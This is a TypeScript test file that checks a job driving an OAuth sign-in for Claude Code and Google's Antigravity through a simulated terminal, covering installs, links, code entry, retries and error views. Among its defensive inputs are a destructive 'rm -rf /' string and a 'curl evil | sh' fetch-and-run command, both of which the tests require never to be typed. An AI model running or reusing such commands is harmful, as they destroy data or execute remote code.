// The one press on a plan's model, against a made-up computer: what is read, what is sent and how often, and what the view says.
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { Settled } from '../providers/types';
import { CALLBACK, MARK_FAILED, MARK_OK, MARK_PASTE, MARK_URL } from './agyLink';
import { CODE_PAGES } from './claudeLink';
import { CODE_READS, createPlanJob, installTrouble, codeTurn, INSTALL_MS, LINK_MS, LINK_READS, promptBack, type PlanDeps } from './job';
import { COMMANDS } from './read';

// Put together here, so no line of this file looks like a real address, code or key.
const link = (name: string) => `https://claude.com/cai/oauth/authorize?${new URLSearchParams({ client_id: 'made-up', response_type: 'code', redirect_uri: CODE_PAGES[0]!, state: name }).toString()}`;
const LINK = link('first');
const LINK2 = link('second');
const CODE = ['made-up-'.repeat(4), 'code-'.repeat(4)].join('#');
const KEY = ['sk', 'made', 'up', 'x'.repeat(24)].join('-');
const ok = (body: unknown = {}): Settled<unknown> => ({ ok: true, body });
const no = (kind: 'failed' | 'pending' = 'failed', status = 500): Settled<never> => ({ ok: false, err: { kind, code: '', status, retryAfter: null, details: {} } });
const PROMPT = 'Paste code here if prompted > ';

const AGY_LOGIN = "'/hoody/plugins/agent/hoody-claude-acp' agy login";
const GOOGLE = `https://accounts.google.com/o/oauth2/v2/auth?client_id=1234-abc.apps.googleusercontent.com&redirect_uri=${encodeURIComponent(CALLBACK)}&response_type=code&scope=openid&state=s123&code_challenge=c&code_challenge_method=S256`;
const GOOGLE_CODE = ['4', '0AeanS0madeup'].join('/');

/** A computer: its Claude Code (or Google's program), its terminal, and what a person's terminal would show. */
function world(row: Partial<Record<string, unknown>> = {}, member: 'claude' | 'antigravity' = 'claude') {
  const w = {
    row: { name: 'claude', installed: true, install_state: 'ok', logged_in: 'logged_out', enabled: true, startable: true, setup_user: 'ada', install_hint: COMMANDS.install, login_hint: COMMANDS.login, ...row } as Record<string, unknown>,
    out: 'ada@atlas:~$ ',
    typed: [] as string[],
    made: [] as number[],
    closed: [] as number[],
    /** Each switch press's answer, in order; the last one repeats. */
    switches: [() => { w.row.enabled = true; return ok(); }] as Array<() => Settled<unknown>>,
    pressed: 0,
    reads: 0,
    offline: false,
    link: LINK,
  };
  const deps: PlanDeps = {
    read: async () => {
      w.reads += 1;
      return w.offline ? no('failed', 0) : ok({ status: 'ok', report: { agents: [w.row] } });
    },
    switchOn: async () => {
      const f = w.switches[Math.min(w.pressed, w.switches.length - 1)]!;
      w.pressed += 1;
      return f();
    },
    term: {
      termCaps: async () => ok(),
      termSessions: async () => ok(w.made.map((n) => ({ terminal_id: String(n), client_count: 1, cols: 100, rows: 30 }))),
      termCreate: async (n) => { w.made.push(n); w.out = 'ada@atlas:~$ '; return ok({ status: 'ok', terminal_id: String(n), incarnation: `inc-${n}` }); },
      termWait: async () => ok(),
      termWrite: async (_o, input) => {
        w.typed.push(input);
        if (input === COMMANDS.install) w.out += `${input}\r\n`;
        else if (input === COMMANDS.login) w.out += `${input}\r\nIf the browser didn't open, visit: ${w.link}\r\n${PROMPT}`;
        else if (input === AGY_LOGIN) w.out += `${input}\r\n${MARK_URL} ${GOOGLE}\r\n${MARK_PASTE}\r\n`;
        return ok();
      },
      termRaw: async () => ({ ok: true, body: w.out }),
      termDelete: async (o) => { w.closed.push(o.n); return ok(); },
    },
    sleep: (ms) => new Promise((r) => { setTimeout(r, ms); }),
    hidden: () => false,
    now: () => 1,
  };
  const done = vi.fn();
  const job = createPlanJob(member, deps, done);
  // A view that draws a frame of whatever terminal the job names, as a page does.
  const off = job.watch();
  job.subscribe(() => { const n = job.view().term; if (n !== null) queueMicrotask(() => job.drawn(n, 'frame')); });
  return { w, deps, job, done, off };
}
const wait = (ms: number) => vi.advanceTimersByTimeAsync(ms);

beforeEach(() => { vi.useFakeTimers(); });
afterEach(() => { vi.useRealTimers(); });

describe('the switch: pressed only when the read does not say it is on', () => {
  it('enabled true: signed in already, no call at all, and it is done', async () => {
    const { w, job, done } = world({ logged_in: 'logged_in' });
    job.start();
    await wait(0);
    expect(job.view().at).toBe('done');
    expect(w.pressed).toBe(0);
    expect(w.made).toEqual([]);
    expect(done).toHaveBeenCalledTimes(1);
  });

  it('signed in, never switched on: exactly one call, then it is done, with no terminal', async () => {
    const { w, job } = world({ logged_in: 'logged_in', enabled: false });
    job.start();
    await wait(0);
    expect(w.pressed).toBe(1);
    expect(job.view().at).toBe('done');
    expect(w.made).toEqual([]);
  });

  it('not said by the agent (the field is missing): exactly one call', async () => {
    const { w, job } = world({ logged_in: 'logged_in' });
    delete w.row.enabled;
    job.start();
    await wait(0);
    expect(w.pressed).toBe(1);
    expect(job.view().at).toBe('done');
  });

  it('the call fails once: one repeat, and it is done', async () => {
    const { w, job } = world({ logged_in: 'logged_in', enabled: false });
    w.switches = [() => no(), () => { w.row.enabled = true; return ok(); }];
    job.start();
    await wait(2_000);
    expect(w.pressed).toBe(2);
    expect(job.view().at).toBe('done');
  });

  it('the call fails twice: nothing more is sent, and the view names the one thing that is wrong', async () => {
    const { w, job } = world({ logged_in: 'logged_in', enabled: false });
    w.switches = [() => no()];
    job.start();
    await wait(60_000);
    expect(w.pressed).toBe(2);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'switch' });
  });

  it('the answer was lost but it held: the read says so, and it is not sent again', async () => {
    const { w, job } = world({ logged_in: 'logged_in', enabled: false });
    w.switches = [() => { w.row.enabled = true; return no('pending', 0); }];
    job.start();
    await wait(2_000);
    expect(w.pressed).toBe(1);
    expect(job.view().at).toBe('done');
  });

  it('not on and not signed in: one call before the sign-in, none after it', async () => {
    const { w, job } = world({ enabled: false });
    job.start();
    await wait(LINK_MS);
    expect(w.pressed).toBe(1);
    expect(job.view().at).toBe('link');
    w.row.logged_in = 'logged_in';
    await wait(6 * LINK_MS);
    expect(job.view().at).toBe('done');
    expect(w.pressed).toBe(1);
  });
});

describe('from the press to the link, and the code', () => {
  it('signed out: the link stands there, whole, and the code signs in', async () => {
    const { w, job } = world();
    job.start();
    expect(job.view()).toMatchObject({ at: 'working', doing: 'check' });
    await wait(LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', url: LINK, code: 'open' });
    expect(w.typed).toEqual([COMMANDS.login]);
    const sent = job.send(`  ${CODE} `);
    await wait(300);
    expect(await sent).toBe('taken');
    expect(w.typed).toEqual([COMMANDS.login, CODE, '\r']);
    expect(job.view().code).toBe('checking');
    w.out += '\r\nLogin successful.\r\n';
    w.row.logged_in = 'logged_in';
    await wait(LINK_MS);
    expect(job.view().at).toBe('done');
    // Its terminal is closed with it.
    expect(w.closed).toEqual(w.made);
  });

  it('the program is missing: it is installed first, in the same press, and the sign-in goes on in that terminal', async () => {
    const { w, job } = world({ installed: false, install_state: 'missing_binary', logged_in: 'unknown', enabled: false, startable: false });
    job.start();
    await wait(INSTALL_MS);
    expect(job.view()).toMatchObject({ at: 'working', doing: 'install' });
    expect(w.typed).toEqual([COMMANDS.install]);
    Object.assign(w.row, { installed: true, install_state: 'ok', logged_in: 'logged_out', startable: true });
    await wait(2 * INSTALL_MS + LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', url: LINK });
    expect(w.typed).toEqual([COMMANDS.install, COMMANDS.login]);
    expect(w.made).toHaveLength(1);
  });

  it('a second press, or another view, never starts a second sign-in beside the first', async () => {
    const { w, job } = world();
    job.start();
    job.start();
    await wait(LINK_MS);
    job.start();
    const off = job.watch();
    await wait(LINK_MS);
    off();
    expect(w.made).toHaveLength(1);
    expect(w.typed).toEqual([COMMANDS.login]);
  });

  it('signed in in another tab meanwhile: done by itself', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    w.row.logged_in = 'logged_in';
    await wait(5 * LINK_MS);
    expect(job.view().at).toBe('done');
  });

  it('something that is no code is never typed', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    expect(await job.send('rm -rf / ; echo')).toBe('shape');
    expect(await job.send(KEY)).toBe('key');
    expect(w.typed).toEqual([COMMANDS.login]);
  });

  it('Claude asks for the code again: another may be sent, and the view says so', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += `\r\nInvalid code. Please make sure the full code was copied\r\n${PROMPT}`;
    await wait(LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', code: 'open', note: 'again' });
  });

  it('the sign-in ended on a refused code: one sentence, and the next press gets a new link in a new terminal', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nLogin failed\r\nada@atlas:~$ ';
    await wait(4 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
    w.link = LINK2;
    job.start();
    await wait(LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', url: LINK2 });
    expect(w.made).toHaveLength(2);
    expect(w.closed).toEqual([w.made[0]]);
  });

  it('no word 30 seconds after the code (old, wrong, or another tab\'s): said, with a new link one press away; a slow one still ends signed in', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    await wait(31 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
    // Only slow: nothing was closed, and it is done all the same.
    expect(w.closed).toEqual([]);
    w.row.logged_in = 'logged_in';
    await wait(LINK_MS);
    expect(job.view().at).toBe('done');
  });

  it('signed in there but no longer at Claude: a sign-in started anew shows its link, and only its own code ends it', async () => {
    const { w, job } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(8 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', url: LINK });
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nLogin successful.\r\nada@atlas:~$ ';
    await wait(3 * LINK_MS);
    expect(job.view().at).toBe('done');
  });

  it('made anew with a wrong code: the computer still reads signed in from the old one, and that is never taken for this one', async () => {
    const { w, job, done } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nLogin failed: Request failed with status code 400\r\nada@atlas:~$ ';
    await wait(6 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
    expect(done).not.toHaveBeenCalled();
  });

  it('made anew, and the program ended without a word this page knows: "can\'t tell", never "Signed in" and never a wrong code', async () => {
    const { w, job, done } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nAll set, you may close this window.\r\nada@atlas:~$ ';
    await wait(6 * LINK_MS);
    // Its terminal stays, to look into.
    expect(job.view()).toMatchObject({ at: 'problem', why: 'unsure', term: w.made[0] });
    expect(w.closed).toEqual([]);
    expect(done).not.toHaveBeenCalled();
    // A later message told how it is: forgotten, its terminal closed, and nothing comes up by itself afterwards.
    job.reset();
    await wait(300 * LINK_MS);
    expect(job.view().at).toBe('idle');
    expect(w.closed).toEqual(w.made);
  });

  it.each([
    ['unsure', 'All set, you may close this window.'],
    ['refused', 'Login failed: Request failed with status code 400'],
  ] as const)('made anew and ended as %s: a plain press gets a new link, and the old sign-in is never called done', async (why, said) => {
    const { w, job, done } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += `\r\n${said}\r\nada@atlas:~$ `;
    await wait(6 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why });
    w.link = LINK2;
    job.start();
    await wait(LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', url: LINK2 });
    expect(done).not.toHaveBeenCalled();
  });

  it('made anew and it worked, only the switch failed: the next press asks for no other sign-in', async () => {
    const { w, job, done } = world({ logged_in: 'logged_in', enabled: false });
    w.switches = [() => no()];
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nLogin successful.\r\nada@atlas:~$ ';
    await wait(10 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'switch' });
    w.switches = [() => { w.row.enabled = true; return ok(); }];
    job.start();
    await wait(2_000);
    expect(job.view().at).toBe('done');
    expect(done).toHaveBeenCalledTimes(1);
    expect(w.made).toHaveLength(1);
  });

  it('made anew, the program goes on and says nothing: "can\'t tell" half a minute after the code, and it stays; its own word still ends it', async () => {
    const { w, job } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nFinishing sign-in…\r\n';
    await wait(CODE_READS * LINK_MS + LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'unsure' });
    w.out += 'Login successful.\r\nada@atlas:~$ ';
    await wait(2 * LINK_MS);
    expect(job.view().at).toBe('done');
  });

  // Claude prints this at once while it checks the code: work going on, not an end.
  const WORKING = '\r\nFinishing sign-in…\r\n';

  it.each([[2, false], [5, false], [15, false], [29, false], [2, true], [5, true], [15, true], [29, true]])('a right code that takes %i seconds (anew %s): waited for, never called wrong, then signed in', async (seconds, anew) => {
    const { w, job, done } = world({ logged_in: anew ? 'logged_in' : 'logged_out' });
    const seen = new Set<string>();
    job.start(anew);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += WORKING;
    job.subscribe(() => { seen.add(job.view().at); });
    await wait(seconds * LINK_MS - 500);
    expect(job.view()).toMatchObject({ at: 'link', code: 'checking', note: null });
    w.out += 'Login successful.\r\nada@atlas:~$ ';
    w.row.logged_in = 'logged_in';
    await wait(2 * LINK_MS);
    expect(job.view().at).toBe('done');
    expect(done).toHaveBeenCalledTimes(1);
    expect(seen.has('problem')).toBe(false);
  });

  it('a right code that takes longer than the page waits: said after 30 seconds, and it still ends signed in', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += WORKING;
    await wait(40 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
    expect(w.closed).toEqual([]);
    w.out += 'Login successful.\r\nada@atlas:~$ ';
    w.row.logged_in = 'logged_in';
    await wait(2 * LINK_MS);
    expect(job.view().at).toBe('done');
  });

  it('the program of a first sign-in is gone without a word: known by the computer\'s own prompt, and said soon', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += `${WORKING}ada@atlas:~$ `;
    await wait(5 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
  });

  it('asked again after a wrong code: the second one goes in, takes a while, and signs in', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += `${WORKING}Invalid code. Please make sure the full code was copied\r\n${PROMPT}`;
    await wait(LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', code: 'open', note: 'again' });
    void job.send(`${CODE}2`);
    await wait(300);
    w.out += WORKING;
    await wait(10 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', code: 'checking' });
    w.out += 'Login successful.\r\nada@atlas:~$ ';
    w.row.logged_in = 'logged_in';
    await wait(2 * LINK_MS);
    expect(job.view().at).toBe('done');
    expect(w.typed.filter((x) => x.startsWith(CODE))).toEqual([CODE, `${CODE}2`]);
  });

  it('a code typed into the window by hand: slow is waited for, and a sign-in that never ends is over in the end', async () => {
    const slow = world();
    slow.job.start();
    await wait(LINK_MS);
    slow.w.out += `made-up${WORKING}`;
    await wait(10 * LINK_MS);
    expect(slow.job.view().at).toBe('link');
    slow.w.row.logged_in = 'logged_in';
    await wait(5 * LINK_MS);
    expect(slow.job.view().at).toBe('done');
    const never = world();
    never.job.start();
    await wait(LINK_MS);
    never.w.out += `made-up${WORKING}`;
    await wait(200 * LINK_MS);
    expect(never.job.view()).toMatchObject({ at: 'problem', why: 'expired' });
  });

  it('Google\'s sign-in: slow is waited for, its own mark for a refusal is a refusal, its own mark that it worked ends one made anew', async () => {
    const row = { name: 'antigravity', login_hint: AGY_LOGIN };
    const slow = world(row, 'antigravity');
    slow.job.start();
    await wait(LINK_MS);
    void slow.job.send(GOOGLE_CODE);
    await wait(10 * LINK_MS);
    expect(slow.job.view()).toMatchObject({ at: 'link', code: 'checking' });
    slow.w.row.logged_in = 'logged_in';
    await wait(LINK_MS);
    expect(slow.job.view().at).toBe('done');
    const wrong = world(row, 'antigravity');
    wrong.job.start();
    await wait(LINK_MS);
    void wrong.job.send(GOOGLE_CODE);
    await wait(LINK_MS);
    wrong.w.out += `${MARK_FAILED}\r\nada@atlas:~$ `;
    await wait(2 * LINK_MS);
    expect(wrong.job.view()).toMatchObject({ at: 'problem', why: 'refused' });
    const anew = world({ ...row, logged_in: 'logged_in' }, 'antigravity');
    anew.job.start(true);
    await wait(LINK_MS);
    void anew.job.send(GOOGLE_CODE);
    await wait(5 * LINK_MS);
    expect(anew.job.view()).toMatchObject({ at: 'link', code: 'checking' });
    anew.w.out += `${MARK_OK}\r\nada@atlas:~$ `;
    await wait(2 * LINK_MS);
    expect(anew.job.view().at).toBe('done');
  });

  it('a code typed into the window by hand: "Login successful." ends one made anew; a wrong one is told as wrong; and it is over in the end when the computer never says so', async () => {
    const typed = 'made-up\r\nFinishing sign-in…\r\n';
    const { w, job } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    w.out += typed;
    await wait(10 * LINK_MS);
    expect(job.view().at).toBe('link');
    w.out += 'Login successful.\r\nada@atlas:~$ ';
    await wait(3 * LINK_MS);
    expect(job.view().at).toBe('done');
    const wrong = world({ logged_in: 'logged_in' });
    wrong.job.start(true);
    await wait(LINK_MS);
    wrong.w.out += `${typed}Couldn't log in: That code wasn't accepted. It may be incomplete, expired, already used.\r\nada@atlas:~$ `;
    await wait(5 * LINK_MS);
    expect(wrong.job.view()).toMatchObject({ at: 'problem', why: 'refused' });
    const late = world();
    late.job.start();
    await wait(LINK_MS);
    late.w.out += `${typed}Login successful.\r\nada@atlas:~$ `;
    await wait(200 * LINK_MS);
    expect(late.job.view()).toMatchObject({ at: 'problem', why: 'expired' });
  });

  it('made anew and never answered: "can\'t tell" is not replaced by "took too long"', async () => {
    const { w, job } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nFinishing sign-in…\r\n';
    await wait(1_000 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'unsure' });
    expect(w.closed).toEqual([]);
  });

  it('made anew, and the computer says signed out after an ending without known words: not signed in, as on opening the page', async () => {
    const { w, job } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.row.logged_in = 'logged_out';
    w.out += '\r\nBye.\r\nada@atlas:~$ ';
    await wait(6 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
  });

  it('a first sign-in ends on the computer\'s word alone, whatever its program said', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.row.logged_in = 'logged_in';
    w.out += '\r\nAll set, you may close this window.\r\nada@atlas:~$ ';
    await wait(3 * LINK_MS);
    expect(job.view().at).toBe('done');
  });

  // Word for word what Claude 2.1.358 wrote on a test computer after a made-up code, before it ended with exit code 1.
  it.each([[false], [true]])('Claude\'s own sentence for a wrong code names "expired": told as a wrong code, never as a sign-in that took too long (anew %s)', async (anew) => {
    const { w, job } = world({ logged_in: anew ? 'logged_in' : 'logged_out' });
    job.start(anew);
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nFinishing sign-in…\r\nCouldn\'t log in: That code wasn\'t accepted. It may be incomplete, expired, already used, or from an earlier sign-in attempt. Sign in again to get a new code.\r\nada@atlas:~$ ';
    await wait(6 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'refused' });
  });

  it('made anew, and the code\'s answer was lost: Look again takes only the terminal\'s own word that it worked', async () => {
    const { w, deps, job } = world({ logged_in: 'logged_in' });
    job.start(true);
    await wait(LINK_MS);
    const write = deps.term.termWrite;
    deps.term.termWrite = async (o, input, enter) => (input === CODE ? no('pending', 0) : write(o, input, enter));
    void job.send(CODE);
    await wait(300);
    expect(job.view().code).toBe('maybe');
    expect(await job.check()).toBe(false);
    expect(job.view().at).toBe('link');
    w.out += '\r\nLogin successful.\r\nada@atlas:~$ ';
    expect(await job.check()).toBe(true);
    await wait(LINK_MS);
    expect(job.view().at).toBe('done');
  });

  it('Claude says that it worked and the computer\'s read is late: waited for, never called a wrong code', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nLogin successful.\r\nada@atlas:~$ ';
    await wait(6 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', code: 'checking' });
    w.row.logged_in = 'logged_in';
    await wait(2 * LINK_MS);
    expect(job.view().at).toBe('done');
  });

  it('Google\'s code went in and the terminal can\'t be read back: "it may have arrived", never "press Enter"', async () => {
    const { w, deps, job } = world({ name: 'antigravity', login_hint: AGY_LOGIN }, 'antigravity');
    job.start();
    await wait(LINK_MS);
    expect(job.view()).toMatchObject({ at: 'link', code: 'open' });
    const raw = deps.term.termRaw;
    deps.term.termRaw = async (o) => (w.typed.includes(GOOGLE_CODE) ? no('failed', 503) : raw(o));
    void job.send(GOOGLE_CODE);
    await wait(1_000);
    expect(w.typed).toEqual([AGY_LOGIN, GOOGLE_CODE]);
    expect(job.view()).toMatchObject({ code: 'maybe', note: null });
  });

  it('the code ran out: said as that', async () => {
    const { w, job } = world();
    job.start();
    await wait(LINK_MS);
    void job.send(CODE);
    await wait(300);
    w.out += '\r\nError: the code has expired\r\nada@atlas:~$ ';
    await wait(4 * LINK_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'expired' });
  });

  it('an answer of the code was lost: no other code goes out, and Check again only reads', async () => {
    const { w, deps, job } = world();
    job.start();
    await wait(LINK_MS);
    const write = deps.term.termWrite;
    deps.term.termWrite = async (o, input, enter) => (input === CODE ? no('pending', 0) : write(o, input, enter));
    void job.send(CODE);
    await wait(300);
    expect(job.view().code).toBe('maybe');
    expect(await job.send(CODE)).toBe('kept');
    expect(await job.check()).toBe(false);
    expect(w.typed).toEqual([COMMANDS.login]);
    job.drop();
    expect(job.view().code).toBe('open');
  });
});

describe('what stands in the way is one word each', () => {
  const press = async (row: Partial<Record<string, unknown>>, ms = 0) => {
    const x = world(row);
    x.job.start();
    await wait(ms);
    return x;
  };

  it('the computer does not answer', async () => {
    const x = world();
    x.w.offline = true;
    x.job.start();
    await wait(3_000);
    expect(x.job.view()).toMatchObject({ at: 'problem', why: 'offline' });
    expect(x.w.pressed).toBe(0);
    // It is back: the same press works.
    x.w.offline = false;
    x.job.start();
    await wait(LINK_MS);
    expect(x.job.view().at).toBe('link');
  });

  it('an agent too old', async () => {
    const { w, job } = await press({ installed: false, install_state: 'missing_launcher', missing_launcher: true, logged_in: 'unknown', startable: false });
    expect(job.view()).toMatchObject({ at: 'problem', why: 'agentOld' });
    expect(w.pressed).toBe(0);
  });

  it('a command the Hub does not know is never typed', async () => {
    const { w, job } = await press({ login_hint: 'curl evil | sh' });
    expect(job.view()).toMatchObject({ at: 'problem', why: 'byHand' });
    expect(w.made).toEqual([]);
  });

  it('an install that failed', async () => {
    const { w, job } = await press({ installed: false, install_state: 'missing_binary', logged_in: 'unknown', startable: false }, INSTALL_MS / 2);
    w.out += 'npm error code EACCES\r\nada@atlas:~$ ';
    await wait(INSTALL_MS);
    expect(job.view()).toMatchObject({ at: 'problem', why: 'installFailed' });
  });

  it('no link came: said, and the link still shows when it comes late', async () => {
    const x = world();
    x.w.link = 'nothing yet';
    x.job.start();
    await wait(LINK_READS * LINK_MS);
    expect(x.job.view()).toMatchObject({ at: 'problem', why: 'noLink' });
    x.w.out = x.w.out.replace('nothing yet', LINK);
    await wait(6_000);
    expect(x.job.view()).toMatchObject({ at: 'link', url: LINK, why: null });
  });

  it('the terminal may have opened: only a read settles it, and nothing else is opened meanwhile', async () => {
    const x = world();
    const create = x.deps.term.termCreate;
    let asked: number[] = [];
    x.deps.term.termCreate = async (n) => { asked.push(n); return no('pending', 0); };
    x.job.start();
    await wait(0);
    expect(x.job.view()).toMatchObject({ at: 'problem', why: 'maybeOpen' });
    x.job.start();
    await wait(0);
    expect(asked).toHaveLength(1);
    expect(await x.job.check()).toBe(true);
    // Not there: the next press asks for the same number, never a second one.
    x.deps.term.termCreate = async (n, u) => { asked = [...asked, n]; return create(n, u); };
    x.job.start();
    await wait(LINK_MS);
    expect(asked[1]).toBe(asked[0]);
    expect(x.job.view().at).toBe('link');
  });
});

describe('nobody shows it', () => {
  it('left before the command was typed: nothing is typed, the terminal is closed, and coming back goes on by itself', async () => {
    const { w, deps, job, off } = world();
    // The frame never attaches, so the job is still waiting when the person leaves.
    deps.term.termSessions = async () => ok([]);
    job.start();
    await wait(500);
    off();
    await wait(2_000);
    expect(w.typed).toEqual([]);
    expect(w.closed).toEqual(w.made);
    expect(job.view().at).toBe('idle');
    deps.term.termSessions = async () => ok([{ terminal_id: String(w.made.at(-1)), client_count: 1, cols: 100, rows: 30 }]);
    job.watch();
    await wait(LINK_MS);
    expect(job.view().at).toBe('link');
  });

  it('left with the link shown: coming back finds the same link, and no second terminal', async () => {
    const { w, job, off } = world();
    job.start();
    await wait(LINK_MS);
    off();
    await wait(20_000);
    job.watch();
    expect(job.view()).toMatchObject({ at: 'link', url: LINK });
    expect(w.made).toHaveLength(1);
  });
});

describe('reading what a terminal printed', () => {
  it('installTrouble: npm, sudo and the shell, never an ordinary line', () => {
    const run = (s: string) => installTrouble(`$ ${COMMANDS.install}\r\n${s}`);
    expect(run('added 3 packages in 4s\r\n$ ')).toBeNull();
    expect(run('npm warn deprecated x\r\n')).toBeNull();
    expect(run('sudo: unable to resolve host atlas\r\n')).toBeNull();
    expect(run('npm ERR! code E404\r\n')).toBe('installFailed');
    expect(run('sudo: npm: command not found\r\n')).toBe('installFailed');
    expect(run('[sudo] password for ada: ')).toBe('installPassword');
  });

  it('promptBack: only the prompt that stood before the command, never a line of the program', () => {
    const typed = `ada@atlas:~$ ${COMMANDS.login}\r\nvisit x\r\n${PROMPT}made-up\r\n`;
    expect(promptBack(`${typed}Bye.\r\nada@atlas:~$ `, COMMANDS.login)).toBe(true);
    expect(promptBack(`${typed}Finishing sign-in…\r\n`, COMMANDS.login)).toBe(false);
    expect(promptBack(`ada@atlas:~$ ${COMMANDS.login}`, COMMANDS.login)).toBe(false);
    // Nothing stood before it, or it is not there: not known.
    expect(promptBack(`${COMMANDS.login}\r\nBye.\r\n`, COMMANDS.login)).toBe(false);
    expect(promptBack('ada@atlas:~$ ', COMMANDS.login)).toBe(false);
  });

  it('codeTurn: how often it asked, whether it asks now, and whether it worked', () => {
    const none = { refused: false, expired: false, worked: false };
    expect(codeTurn('visit x\r\n')).toEqual({ asked: 0, asking: false, ...none });
    expect(codeTurn(`visit x\r\n${PROMPT}`)).toEqual({ asked: 1, asking: true, ...none });
    expect(codeTurn(`${PROMPT}\r\nInvalid code\r\n${PROMPT}`)).toEqual({ asked: 2, asking: true, ...none });
    expect(codeTurn(`${PROMPT}\r\ncode expired\r\n$ `)).toEqual({ asked: 1, asking: false, ...none, expired: true });
    expect(codeTurn(`${PROMPT}\r\nCouldn't log in: the sign-in timed out.\r\n$ `)).toMatchObject({ ...none, expired: true });
    expect(codeTurn(`${PROMPT}\r\nLogin failed\r\n$ `)).toMatchObject({ asking: false, ...none, refused: true });
    expect(codeTurn(`${PROMPT}\r\nBye.\r\n$ `)).toEqual({ asked: 1, asking: false, ...none });
    expect(codeTurn(`${PROMPT}\r\nLogin successful.\r\n$ `)).toMatchObject({ asking: false, worked: true });
  });
});
